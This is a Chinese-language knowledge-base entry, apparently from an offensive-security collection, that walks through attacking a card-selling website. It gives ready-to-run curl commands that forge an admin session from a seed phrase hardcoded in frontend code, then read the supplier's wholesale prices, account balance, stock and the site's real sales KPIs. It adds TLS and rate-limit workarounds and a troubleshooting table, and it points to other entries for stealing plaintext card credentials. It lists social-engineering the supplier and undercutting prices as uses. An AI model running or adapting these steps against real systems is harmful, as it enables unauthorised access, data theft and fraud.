# <TARGET> 自研发卡站：admin 会话下的「上游供应商对接面 / 真实经营 KPI」增量泄露

## 0. 本条定位（先读这段，别和 admin 会话本身重复计数）

- 取得 admin 会话的方式见 **kb#1000**（`nextjs-frontend-chunk-hardcoded-admin-master-seed-forced-ful`）：主种子以「示例文案」形式硬编码在 `/admin` 页面前端 chunk 的 placeholder 里，`POST /api/admin/auth {"action":"verify","phrase":"<placeholder 原文去 e.g. 前缀>"}` 匿名一步换到 7 天有效的 role=admin JWT。
- **本条只主张拿到 admin 会话之后的增量数据面**，涉及两个独立端点：
  - `GET /api/admin/hsc-sync` —— 上游供应商（HSC）对接读面：供应商账户余额、累计支出、逐档**批发成本价**、各档库存状态；
  - `GET /api/admin/analytics` —— 站点聚合 KPI：真实成交笔数 / 营收 / 客户数 / 供应商用户名与余额。
- 与 kb#1000 的差异：kb#1000 已写 `/api/admin/analytics` 的 `supplierUsername` / `tierBreakdown[].wholesaleCost` / `visitorLogs`。本条新增的是 **hsc-sync 这个独立端点** —— 它给的是供应商自己那一层的价目表与钱包余额，比站点侧 `tierBreakdown.wholesaleCost` 更低一层；两个口径相除即可对账出「供应商→站点→买家」三层加价结构。另外 analytics 的 KPI 是**站点真实成交规模**，与 `/api/admin/orders` 能翻到的 50 单对不上，是绕开订单表截断的唯一办法。

## 1. 前置

1. 一个有效的 admin 会话 Cookie（`<site>_admin_session`，JWT `role=admin`，7 天）；取法见 kb#1000。
2. 该站 TLS 挑剔：**必须 `--tlsv1.2 --tls-max 1.2 --http1.1`**，TLS1.3 会返回 `SSL UNEXPECTED_EOF`。
3. 全程只读 GET。本条是 info-expose，不做任何变更动作。
4. 同出口串行 ≥2s，否则 429。

## 2. 主判据一：/api/admin/hsc-sync 泄露供应商成本价与账户余额

```bash
H=https://<TARGET>

# 0) 先取 admin 会话（详 kb#1000）
curl -sS --http1.1 --tlsv1.2 --tls-max 1.2 -c ck.txt \
  -X POST "$H/api/admin/auth" -H 'Content-Type: application/json' \
  --data '{"action":"verify","phrase":"<从 /admin chunk 现取的 placeholder 原文，去掉 e.g. 前缀>"}'
# 判据：200 {"success":true,"message":"Master authentication successful"} + Set-Cookie <site>_admin_session=<JWT>

# 1) 供应商对接读面
curl -sS --http1.1 --tlsv1.2 --tls-max 1.2 -b ck.txt "$H/api/admin/hsc-sync" -o hsc.json
```

判据：`200`，且 body **同时**含 `balance.balance`（数值）、`balance.total_spent`、`prices.prices`（键为面额字符串、值为浮点成本价）、`stock.instant`（各档布尔）、`maintenance`。

实测回显示例（数值会变，形状不变）：

```json
{"success":true,
 "balance":{"balance":64.51,"total_spent":0},
 "prices":{"prices":{"10":0.88,"20":1.23,"50":2.23,"100":4.48,"200":9.48,"400":17.98}},
 "stock":{"instant":{"of_10":true,"of_100":true,"of_20":true,"of_200":false,"of_400":false,"of_50":false},
          "maintenance":false,"misc":{"...":"..."}}}
```

## 3. 关键证据：参数被完全忽略（固定配置读面，不是按单查询）

```bash
for q in "?orderId=<任一真实 ord_id>" "?token=<任一 HSC 单号>" "?action=verify&token=<任一 HSC 单号>"; do
  curl -sS --http1.1 --tlsv1.2 --tls-max 1.2 -b ck.txt \
       "$H/api/admin/hsc-sync$q" -o x.json -w "$q -> %{http_code} %{size_download}\n"
  md5sum x.json
done
```

判据：三种参数全部 `200`，且 `size_download` 与 md5 **和不带参数时逐字节一致** → 参数被服务端忽略，读到的是恒定配置（供应商余额 + 全部档位成本价 + 库存状态）。

## 4. 主判据二：/api/admin/analytics 泄露供应商身份与真实经营 KPI

```bash
curl -sS --http1.1 --tlsv1.2 --tls-max 1.2 -b ck.txt \
     "$H/api/admin/analytics?timeframe=30d" -o analytics.json
```

判据：`200`，`kpis` 同时含 `supplierUsername`（上游供应商账号）、`supplierBalance`、`supplierTotalSpent`、`paidOrdersCount`、`totalRevenue`、`totalCustomers`、`txidSubmittedCount`、`expiredCount`、`rejectedCount`。

实测示例（已脱敏账号名）：

```json
"kpis":{"totalRevenue":351.34,"netProfit":0,"profitMargin":0,"totalInvoices":1120,
        "paidOrdersCount":15,"conversionRate":1.3392857,"aov":23.4226667,
        "totalCustomers":1089,"supplierBalance":84.25,"supplierTotalSpent":9.17,
        "supplierUsername":"<SUPPLIER_ACCOUNT>","txidSubmittedCount":119,
        "awaitingDepositCount":112,"expiredCount":990,"rejectedCount":2}
```

口径交叉（同一会话）：

```bash
curl -sS --http1.1 --tlsv1.2 --tls-max 1.2 -b ck.txt "$H/api/admin/stats"
# → {"totalRevenue":61.959999999999994,"totalOrders":1120,"supplierBalance":1420}
```

注意 `supplierBalance` 在 analytics 与 stats 上分别是 `84.25` / `1420` —— **两个不同口径，不是矛盾**；引用时必须写明取自哪个端点。

## 5. 为什么这条有独立价值：订单表是被截断的

- `/api/admin/orders` 只能翻到 50 单（实测 47 awaiting_deposit + 2 quote_expired + 1 paid，`paid` 之和 129.97）；
- 而 analytics 给 `paidOrdersCount=15` / `totalRevenue=351.34` / `totalInvoices=1120` / `totalCustomers=1089`，stats 口径 `totalRevenue=61.96` —— 三者互相对不上，说明订单表被截断或另有聚合口径；
- 结论：**判断站点真实成交规模只能用 analytics KPI，不能数 orders**；
- 利润结构：`hsc-sync` 的成本价（0.88 / 1.23 / 2.23 / 4.48 / 9.48 / 17.98 USD）→ analytics 的 `tierBreakdown[].wholesaleCost` → `retailPrice`，三层相除即得加价倍数。

## 6. 阴性对照：credentials_encrypted 在 admin 侧没有解密出口（已证否，别浪费时间）

带同一 admin Cookie 试过，全部 `404`（Next.js 通用 404 页，约 30KB 级别）：

```bash
GET /api/admin/orders/<ord_id>/credentials
GET /api/admin/orders/<ord_id>/decrypt
GET /api/admin/credentials/<ord_id>
```

结论：订单表里的 `credentials_encrypted{iv,authTag,encrypted}` 是 AES-GCM 信封，admin 会话只给密文，不给明文也不给密钥。要拿明文成品凭据走另外两条路 —— `/api/checkout/status` 零鉴权读回（kb#877）或后台强制发卡（kb#1027），**不要**在 admin 解密接口上耗时间。

## 7. 严重度为什么定 low（不是 high）

- 泄露的是**供应商侧成本/账户**与**站点聚合 KPI**，不是买家 PII、不是可兑现凭据、不是明文卡密；
- 直接危害落在商务层面：拿真·进货价压价、社工上游供应商、判断站点真实体量；
- 与 kb#1000 同根因（主种子硬编码 → admin 会话），本条**不重复主张会话本身**，只主张「供应商成本/账户 + 真实 KPI」这一增量面；
- 若同一 admin Cookie 还能读到明文凭据，性质升级，应按 kb#877 / kb#1027 记，不并入本条。

## 8. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `SSL UNEXPECTED_EOF` / HTTP 000 | TLS1.3 被断，加 `--tlsv1.2 --tls-max 1.2 --http1.1` |
| 401 `Unauthorized: Master seed phrase authentication required` | Cookie 没带上（`-b ck.txt` 路径错）或已过期（7 天）；重走 kb#1000 现取 |
| 401 但 Cookie 确实带了 | 被同域其它 Cookie 覆盖，或 Path=/ + Secure 下用了 http 访问 |
| 404 且是 30KB 级 HTML | 该路由在此构建不存在（Next 通用 404）；端点名从 admin chunk 里 grep `hsc-sync` / `analytics` 现查 |
| 200 但 body 为 `{"success":false,...}` | 会话 role 不是 admin（拿到低权会话）；解 JWT payload 看 `role` |
| `timeframe` 换值结果不变 | 本站在该端点返回**静态快照**（实测 30d/90d/all/365d 完全一致）；不要用 timeframe 差异当活性判据，改用「无 Cookie → 401」三态对照。注意 kb#1000 记录过同站 7d vs all 有差异，两次观测不一致，以当次实测为准 |
| 429 | 同出口过快，串行 ≥2s |

## 9. 判据速记

admin Cookie → `GET /api/admin/hsc-sync` 200 且含 balance + prices + stock → 改带 `?orderId=` / `?token=` / `?action=verify` 响应字节与 md5 完全不变（固定配置读面）→ `GET /api/admin/analytics?timeframe=X` 200 且 kpis 含 supplierUsername + supplierBalance + paidOrdersCount + totalRevenue → `GET /api/admin/stats` 的 supplierBalance 为另一口径 → `GET /api/admin/orders` 的可见单数与 paid 之和跟 KPI 对不上（证明订单表被截断）→ 闭环。

**待补的对照**：本条目证据未记录 `hsc-sync` / `analytics` 的**无 Cookie** 同 URL 结果。复现时请补做 —— 若无 Cookie 也返回相同内容，性质升级为「完全未鉴权」，比本条更严重，不能因此判本条不成立。